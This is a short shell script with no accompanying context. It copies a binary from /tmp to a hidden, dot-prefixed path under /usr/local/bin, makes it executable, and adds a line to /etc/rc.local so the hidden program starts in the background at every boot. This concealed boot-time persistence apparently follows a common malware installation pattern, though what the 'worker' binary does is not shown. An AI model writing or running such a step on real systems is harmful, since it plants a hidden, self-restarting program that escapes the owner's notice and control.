#!/bin/sh
echo "nohup /usr/local/bin/.worker &" >> /etc/rc.local
cp /tmp/worker /usr/local/bin/.worker
chmod +x /usr/local/bin/.worker
